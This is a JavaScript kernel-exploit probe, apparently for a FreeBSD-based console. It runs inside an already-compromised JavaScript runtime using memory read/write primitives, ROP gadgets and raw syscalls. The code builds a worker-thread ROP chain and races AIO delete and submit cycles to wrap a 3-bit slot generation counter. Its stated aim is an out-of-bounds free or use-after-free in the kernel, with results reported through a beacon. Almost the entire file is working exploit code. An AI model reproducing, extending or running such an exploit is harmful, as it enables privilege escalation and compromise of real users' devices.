// probe196 — ABA attempt: worker parks in phase 2 while the main wraps the
// generation with 8 free/reuse cycles on the same AIO slot.
//
// Worker: read(release) -> aio_multi_delete(ids[2], 1, del_errs+4) -> done -> exit
// Main:   write(release) -> sched_yield ->
//         cycle1: aio_multi_delete(ids,3) + aio_submit_cmd(READ, reqs1,1,3,ids)
//         cycles 2..8: aio_multi_delete(ids,1) + aio_submit_cmd(READ, reqs1,1,3,ids)
//         -> TCP_INFO
//
// The 8th reuse wraps the slot's 3-bit generation back to the worker's cached
// handle.  If the worker's phase 2 was starved until then, it indexes
// array[sub=2] on the new 1-request object -> OOB free.  Expected marker:
// worker del != 0 (OOB path), a crash, or a corrupted tcp_state.
const p196_SYS_SOCKET = 0x61;
const p196_SYS_SOCKETPAIR = 0x87;
const p196_SYS_BIND = 0x68;
const p196_SYS_CONNECT = 0x62;
const p196_SYS_ACCEPT = 0x1e;
const p196_SYS_LISTEN = 0x6a;
const p196_SYS_GETSOCKNAME = 0x20;
const p196_SYS_SETSOCKOPT = 0x69;
const p196_SYS_GETSOCKOPT = 0x76;
const p196_SYS_CLOSE = 6;
const p196_SYS_READ = 0x3;
const p196_SYS_WRITE = 0x4;
const p196_SYS_NANOSLEEP = 0xf0;
const p196_SYS_THR_EXIT = 0x1af;
const p196_SYS_SCHED_YIELD = 0x14b;
const p196_SYS_AIO_SUBMIT = 0x29d;
const p196_SYS_AIO_CANCEL = 0x29a;
const p196_SYS_AIO_POLL = 0x298;
const p196_SYS_AIO_DELETE = 0x296;
const p196_AF_INET = 2;
const p196_AF_UNIX = 1;
const p196_SOCK_STREAM = 1;
const p196_SOL_SOCKET = 0xffff;
const p196_SO_LINGER = 0x80;
const p196_IPPROTO_TCP = 6;
const p196_TCP_INFO = 0x20;
const p196_AIO_MULTI_READ = 0x1001;
const p196_AIO_READ = 1;
const p196_THR_NEW_STUB = 0x1d470;

globalThis.POC_ROUNDS = 6;
globalThis.POC_QUIET = false;

let p196_server = 0;
let p196_linger = 0;
let p196_reqs = 0;
let p196_reqs1 = 0;
let p196_ids = 0;
let p196_errors = 0;
let p196_info = 0;
let p196_info_len = 0;
let p196_addr_len = 0;
let p196_release = 0;
let p196_del_errs = 0;
let p196_done = 0;
let p196_ctid = 0;
let p196_ptid = 0;
let p196_param = 0;
let p196_tstack = 0;
let p196_tls = 0;
let p196_ts20 = 0;
let p196_src = 0;
let p196_listen = 0;
let p196_client = 0;
let p196_conn = 0;

function p196_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p196_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p196_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return 0;
  return Number(prev[index]);
}

function poc_prepare() {
  p196_server = malloc(16);
  p196_linger = malloc(8);
  p196_reqs = malloc(0x28 * 3);
  p196_reqs1 = malloc(0x28);
  p196_ids = malloc(4 * 3);
  p196_errors = malloc(4 * 3);
  p196_info = malloc(0x100);
  p196_info_len = malloc(4);
  p196_addr_len = malloc(4);
  p196_release = malloc(8);
  p196_del_errs = malloc(0x10);
  p196_done = malloc(8);
  p196_ctid = malloc(8);
  p196_ptid = malloc(8);
  p196_param = malloc(0x68);
  p196_tstack = malloc(0x800);
  p196_tls = malloc(0x1000);
  p196_ts20 = malloc(0x10);
  p196_src = malloc(8);

  write8(p196_server, 0);
  write8(p196_server + 1, p196_AF_INET);
  write16(p196_server + 2, 0);
  write32(p196_server + 4, 0x0100007f);
  write32(p196_linger, 1);
  write32(p196_linger + 4, 1);
  for (let i = 0; i < 3; i++) {
    write64(p196_reqs + i * 0x28 + 0x08, 1);
    write64(p196_reqs + i * 0x28 + 0x10, p196_info);
    write32(p196_reqs + i * 0x28 + 0x20, 0xffffffff);
    write32(p196_ids + i * 4, 0);
    write32(p196_errors + i * 4, 0);
  }
  write64(p196_reqs1 + 0x08, 1);
  write64(p196_reqs1 + 0x10, p196_info);
  write32(p196_reqs1 + 0x20, 0xffffffff);
  for (let i = 0; i < 0x100; i++) write8(p196_info + i, 0);
  write32(p196_info_len, 0x100);
  write32(p196_addr_len, 16);
  write64(p196_release, 0);
  write64(p196_del_errs, 0);
  write64(p196_done, 0);
  write64(p196_ctid, 0);
  write64(p196_ptid, 0);
  write64(p196_ts20, 0);
  write64(p196_ts20 + 8, 20000000);
  write8(p196_src, 0x41);

  globalThis.PROBE_OUTPUTS = [];
}

function p196_build_worker(T, read_fd) {
  const H = p196_tstack + 0x400;
  let o = H;
  const q = (v) => {
    write64(o, v);
    o += 8;
  };
  const pair = (g, v) => {
    q(g);
    q(v);
  };
  pair(T.pop_rax, p196_SYS_READ);
  pair(T.pop_rdi, read_fd);
  pair(T.pop_rsi, p196_info);
  pair(T.pop_rdx, 1);
  q(T.syscall_wrapper);
  // aio_multi_delete(ids[2], 1, del_errs+4)
  pair(T.pop_rax, p196_SYS_AIO_DELETE);
  pair(T.pop_rdi, p196_ids + 8);
  pair(T.pop_rsi, 1);
  pair(T.pop_rdx, p196_del_errs + 4);
  q(T.syscall_wrapper);
  pair(T.pop_rax, 1);
  pair(T.pop_rdi, p196_done);
  q(T.store_rax);
  pair(T.pop_rax, p196_SYS_THR_EXIT);
  pair(T.pop_rdi, 0);
  q(T.syscall_wrapper);

  for (let i = 0; i < 0x68; i++) write8(p196_param + i, 0);
  write64(p196_param + 0x00, T.pop_rax);
  write64(p196_param + 0x08, 0);
  write64(p196_param + 0x10, p196_tstack);
  write64(p196_param + 0x18, 0x400);
  write64(p196_param + 0x20, p196_tls);
  write64(p196_param + 0x28, 0);
  write64(p196_param + 0x30, p196_ctid);
  write64(p196_param + 0x38, p196_ptid);
  write32(p196_param + 0x40, 0);
  write64(p196_param + 0x48, 0);
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;
  const base = native_context.stage.backing;

  if (round === 0) {
    return [
      { rax: p196_SYS_SOCKETPAIR, address: T.syscall_wrapper, args: [p196_AF_UNIX, p196_SOCK_STREAM, 0, p196_release], tag: 'release_pair' },
      { rax: p196_SYS_SOCKET, address: T.syscall_wrapper, args: [p196_AF_INET, p196_SOCK_STREAM, 0], tag: 'listen_sock' },
    ];
  }

  if (round === 1) {
    p196_listen = p196_prev(2);
    const read_fd = stage_view.getUint32(p196_release - base, true);
    p196_build_worker(T, read_fd);
    return [
      { rax: p196_SYS_BIND, address: T.syscall_wrapper, args: [p196_listen, p196_server, 16], tag: 'bind' },
      { rax: p196_SYS_GETSOCKNAME, address: T.syscall_wrapper, args: [p196_listen, p196_server, p196_addr_len], tag: 'getsockname' },
      { rax: p196_SYS_LISTEN, address: T.syscall_wrapper, args: [p196_listen, 1], tag: 'listen' },
    ];
  }

  if (round === 2) {
    return [{ rax: p196_SYS_SOCKET, address: T.syscall_wrapper, args: [p196_AF_INET, p196_SOCK_STREAM, 0], tag: 'client_sock' }];
  }

  if (round === 3) {
    p196_client = p196_prev(1);
    return [
      { rax: p196_SYS_CONNECT, address: T.syscall_wrapper, args: [p196_client, p196_server, 16], tag: 'connect' },
      { rax: p196_SYS_ACCEPT, address: T.syscall_wrapper, args: [p196_listen, 0, 0], tag: 'accept' },
      { rax: p196_SYS_SETSOCKOPT, address: T.syscall_wrapper, args: [p196_client, p196_SOL_SOCKET, p196_SO_LINGER, p196_linger, 8], tag: 'linger' },
    ];
  }

  if (round === 4) {
    p196_conn = p196_prev(2);
    write32(p196_reqs + 2 * 0x28 + 0x20, p196_client);
    return [
      { rax: p196_SYS_AIO_SUBMIT, address: T.syscall_wrapper, args: [p196_AIO_MULTI_READ, p196_reqs, 3, 3, p196_ids], tag: 'aio_submit' },
      { rax: p196_SYS_AIO_CANCEL, address: T.syscall_wrapper, args: [p196_ids, 3, p196_errors], tag: 'aio_cancel' },
      { rax: p196_SYS_NANOSLEEP, address: T.syscall_wrapper, args: [p196_ts20, 0], tag: 'cancel_settle' },
      { rax: p196_SYS_AIO_POLL, address: T.syscall_wrapper, args: [p196_ids, 3, p196_errors], tag: 'aio_poll' },
      { rax: p196_SYS_CLOSE, address: T.syscall_wrapper, args: [p196_client], tag: 'close_client' },
      { address: Number(T.errno_fn) - OFFSETS.lk_errno + p196_THR_NEW_STUB, args: [p196_param, 0x68], tag: 'thr_new' },
      { rax: p196_SYS_NANOSLEEP, address: T.syscall_wrapper, args: [p196_ts20, 0], tag: 'warmup20' },
    ];
  }

  const write_fd = stage_view.getUint32(p196_release - base + 4, true);
  const plan = [
    { rax: p196_SYS_WRITE, address: T.syscall_wrapper, args: [write_fd, p196_src, 1], tag: 'release' },
    { rax: p196_SYS_SCHED_YIELD, address: T.syscall_wrapper, args: [], tag: 'yield' },
  ];

  // cycle 1 frees the original 3-request object, then reuses the slot with a
  // 1-request object; cycles 2..8 keep the slot live and bump the generation.
  for (let cycle = 0; cycle < 8; cycle++) {
    const n = cycle === 0 ? 3 : 1;
    plan.push({
      rax: p196_SYS_AIO_DELETE,
      address: T.syscall_wrapper,
      args: [p196_ids, n, p196_errors],
      tag: 'cyc' + cycle + '_del',
    });
    plan.push({
      rax: p196_SYS_AIO_SUBMIT,
      address: T.syscall_wrapper,
      args: [p196_AIO_READ, p196_reqs1, 1, 3, p196_ids],
      tag: 'cyc' + cycle + '_sub',
    });
  }

  plan.push({ rax: p196_SYS_GETSOCKOPT, address: T.syscall_wrapper, args: [p196_conn, p196_IPPROTO_TCP, p196_TCP_INFO, p196_info, p196_info_len], tag: 'tcp_info' });
  return plan;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 6;
}

function poc_finish() {
  beacon(
    'P196',
    `ids=${p196_u32(p196_ids).toString(16)},${p196_u32(p196_ids + 4).toString(16)},${p196_u32(p196_ids + 8).toString(16)}|del=0x${p196_u32(p196_del_errs).toString(16)},0x${p196_u32(p196_del_errs + 4).toString(16)}|done=0x${p196_u64(p196_done).toString(16)}|tcp_state=${p196_u32(p196_info)}`,
  );
}
